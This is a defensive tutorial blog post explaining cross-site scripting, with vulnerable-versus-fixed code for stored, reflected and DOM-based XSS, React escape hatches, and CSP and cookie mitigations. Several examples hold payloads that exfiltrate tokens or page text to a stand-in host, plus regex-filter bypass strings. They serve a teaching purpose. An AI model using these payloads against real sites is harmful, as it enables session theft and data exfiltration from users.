---
title: "XSS from first principles: how untrusted strings become executable code"
date: 2026-12-31
summary: Why browsers cannot distinguish your code from an attacker's string, concrete bad-vs-fixed examples of Stored, Reflected, and DOM-based XSS, the four escape hatches that still bypass React, and why regex blacklists always fail.
series: web-security
order: 201
part: Browser and frontend
draft: false
---

**What you'll learn:** how a browser's HTML parser turns plain data into executable JavaScript, step-by-step examples of all three XSS types (Stored, Reflected, DOM-based), the four everyday patterns that still sneak past React's escaping, why regex blacklists always break, and how to layer escaping, Strict CSP, and `HttpOnly` cookies.

**Cross-Site Scripting (XSS)** is a client-side attack targeting the **end user's browser and session** (see Threat #1 on the [SaaS threat map](/blog/where-attacks-happen)). It happens when untrusted data — a profile name, a search query, a markdown comment, or a URL hash — is interpreted by the browser as executable JavaScript inside your site's origin.

Once attacker JavaScript runs inside `https://app.example.com`, the browser grants it the **exact same permissions as your own frontend code**: it can read every pixel of private data in the DOM, steal any token stored in `localStorage` or `sessionStorage`, quietly click "Invite admin" or "Export data," and call your authenticated API as the victim.

## Why browsers cannot tell your code from an attacker's string

If you view source on a modern React or Next.js page, you will see dozens of `<script>` tags even if you never wrote one by hand. Three very different actors end up putting scripts into the same HTTP HTML response:

1. **Your framework (the majority):** Next.js injects external JS bundles to hydrate React on the client (turning static HTML into interactive state) plus inline scripts like `self.__next_f.push([...])` to stream server-rendered data to the browser.
2. **Your own integrations:** analytics beacons, sign-in SDKs, or `<script type="application/ld+json">` structured data.
3. **An attacker (when an escaping bug exists):** a raw `<script>` tag or HTML event attribute mixed straight into the document.

```html
<!-- 1. Framework bundle -->
<script src="/_next/static/chunks/main-app-d4e5f6.js" async></script>
<!-- 2. Framework inline hydration data -->
<script>self.__next_f.push([1, "...page data..."])</script>
<!-- 3. Attacker payload if a field is rendered without escaping -->
<script>fetch("https://evil.example/steal?html=" + encodeURIComponent(document.body.innerText))</script>
```

The browser does not know which bytes came from your git repository and which bytes came from a database row edited by a stranger. It parses the HTML stream sequentially and executes every `<script>` or event handler it encounters.

## The three ways XSS happens (with concrete examples)

### 1. Stored XSS (persistent)
The attacker saves a payload in your database (a project name, comment, or support ticket). Every user — including an admin viewing a dashboard — runs the script whenever that record renders.

- **Vulnerable server template:**
  ```ts
  // BAD: concatenating untrusted user bio straight into HTML
  res.send(`<div class="bio">${user.bio}</div>`);
  ```
- **Attacker input:** `<img src="x" onerror="fetch('https://evil.example/steal?t='+localStorage.token)">`
- **What happens:** The browser tries to load image `x`, fails, fires `onerror`, and silently exfiltrates every viewer's `localStorage` token.
- **Fix:** Always render untrusted text through context-aware escaping (`&lt;`, `&gt;`, `&quot;`, `&#39;`, `&amp;`), which modern JSX (`<div className="bio">{user.bio}</div>`) does automatically for text nodes.

### 2. Reflected XSS (non-persistent)
The payload rides inside a link the attacker sends to a victim (via email, Slack, or chat) and is echoed straight back into the HTML response.

- **Vulnerable page:** `GET /search?q=<script>alert(document.domain)</script>` rendered as `<h1>Results for ${req.query.q}</h1>`.
- **What happens:** The victim clicks the link on `app.example.com`, the server reflects the raw query parameter into the HTML, and the script executes in the victim's logged-in tab.
- **Fix:** Escape query parameters at output just like database values; never assume URL parameters are "only seen by the user who typed them."

### 3. DOM-based XSS (entirely in client JavaScript)
The server's HTML response is 100% clean, so a server-side WAF never even sees the payload. Instead, client-side JavaScript reads an untrusted source (like `window.location.search` or `window.location.hash`) and writes it into a dangerous DOM sink.

```ts
// BAD: client code reads ?next= or #msg= and writes raw HTML
const params = new URLSearchParams(window.location.search);
document.getElementById('banner')!.innerHTML = params.get('msg') ?? '';

// GOOD: textContent never parses HTML tags or event handlers
document.getElementById('banner')!.textContent = params.get('msg') ?? '';
```

## Four escape hatches that still sneak past React

React automatically escapes plain text nodes (`<p>{userInput}</p>`), turning `<` into `&lt;`. In modern React/Next.js apps, real XSS bugs almost always enter through four explicit escape hatches:

1. **`dangerouslySetInnerHTML` with unsanitized HTML or markdown:**
   Rendering user markdown or rich text through `marked()` or raw HTML strings without a strict allowlist sanitizer lets `<img src=x onerror=...>` or `<svg onload=...>` slip straight into the DOM. If you genuinely need rich HTML, run it through **DOMPurify** with a tight allowlist (or render markdown directly to React elements via `react-markdown` without `rehype-raw`).
2. **JSON-LD `<script type="application/ld+json">` breakout:**
   This is one of the most common Next.js XSS bugs. Even though `JSON.stringify` escapes quotes, it does **not** escape `<`:
   ```tsx
   // BAD: if title contains `</script><script>evil()</script>`, it breaks out!
   <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: JSON.stringify(data) }} />

   // GOOD: escape '<' as '\u003c' so the HTML parser can never close the script tag
   const safeJson = JSON.stringify(data).replace(/</g, '\\u003c');
   <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: safeJson }} />
   ```
3. **Untrusted `href` or `src` attributes (`javascript:` URLs):**
   React escapes HTML characters in attributes, yet `href="javascript:fetch('https://evil.example')"` contains no `<` or `>` at all! When a user clicks that link, the browser executes the JavaScript payload. Always validate user-supplied URLs with `new URL(input)` and allow **only `https:` or `http:`** (or explicit relative paths starting with `/`).
4. **Inline `<svg>` uploaded by users:**
   SVG is XML, not a flat bitmap — it supports `<script>`, `onload="..."`, and `<a xlink:href="javascript:...">`. Never inject an untrusted SVG directly into the DOM with `dangerouslySetInnerHTML`; either sanitize strictly or render it as a static `<img>` (browsers disable scripts inside `<img src="...">`).

## Why regex blacklists always fail

A tempting shortcut is stripping `<script>` with a regex (`input.replace(/<script>.*<\/script>/gi, '')`). This **always fails** in practice:

- `<img src=x onerror=alert(1)>` — no `<script>` tag at all.
- `<scr<script>ipt>alert(1)</script>` — removing the inner `<script>` stitches the outer pieces back into `<script>`.
- `<a href="&#106;avascript:alert(1)">click</a>` — HTML entity encoding hides the word `javascript:` until the browser decodes it.

Never write custom regex filters for HTML. Use **context-aware escaping** for text, **strict URL scheme allowlists** for links, and a battle-tested HTML parser/sanitizer (**DOMPurify**) when rich text is unavoidable.

## Defence in depth and CI verification

Because a single hurried `dangerouslySetInnerHTML` can bypass escaping, stack three independent layers (matching [Defence in depth](/blog/defence-in-depth-three-stages)):

1. **Stage 1 · Prevent:** rely on framework text escaping, escape `<` as `\u003c` in JSON-LD, validate URL schemes, and enable ESLint/Semgrep rules that flag every new `dangerouslySetInnerHTML` or `innerHTML` for manual review.
2. **Stage 2 · Block:** enforce a [Strict CSP](/blog/strict-csp-vs-allowlists) so injected scripts fail to execute even if an escaping bug reaches production.
3. **Stage 3 · Contain:** keep session credentials in [`HttpOnly` cookies](/blog/cookies-tokens-and-bff) behind a BFF so rogue JavaScript can never steal the raw token for offline reuse.

In CI, add a Playwright test that saves a string like `"><img src=x onerror="window.__xss=1">` into a profile or project title, loads the page in a real browser, and asserts `window.__xss === undefined` and zero CSP violations.

> [!PRINCIPLE] Core principle
> Data is never code. Escape at every rendering context, audit React's four escape hatches tightly, never trust regex blacklists, and treat Strict CSP and `HttpOnly` cookies as the independent backstops when escaping fails.
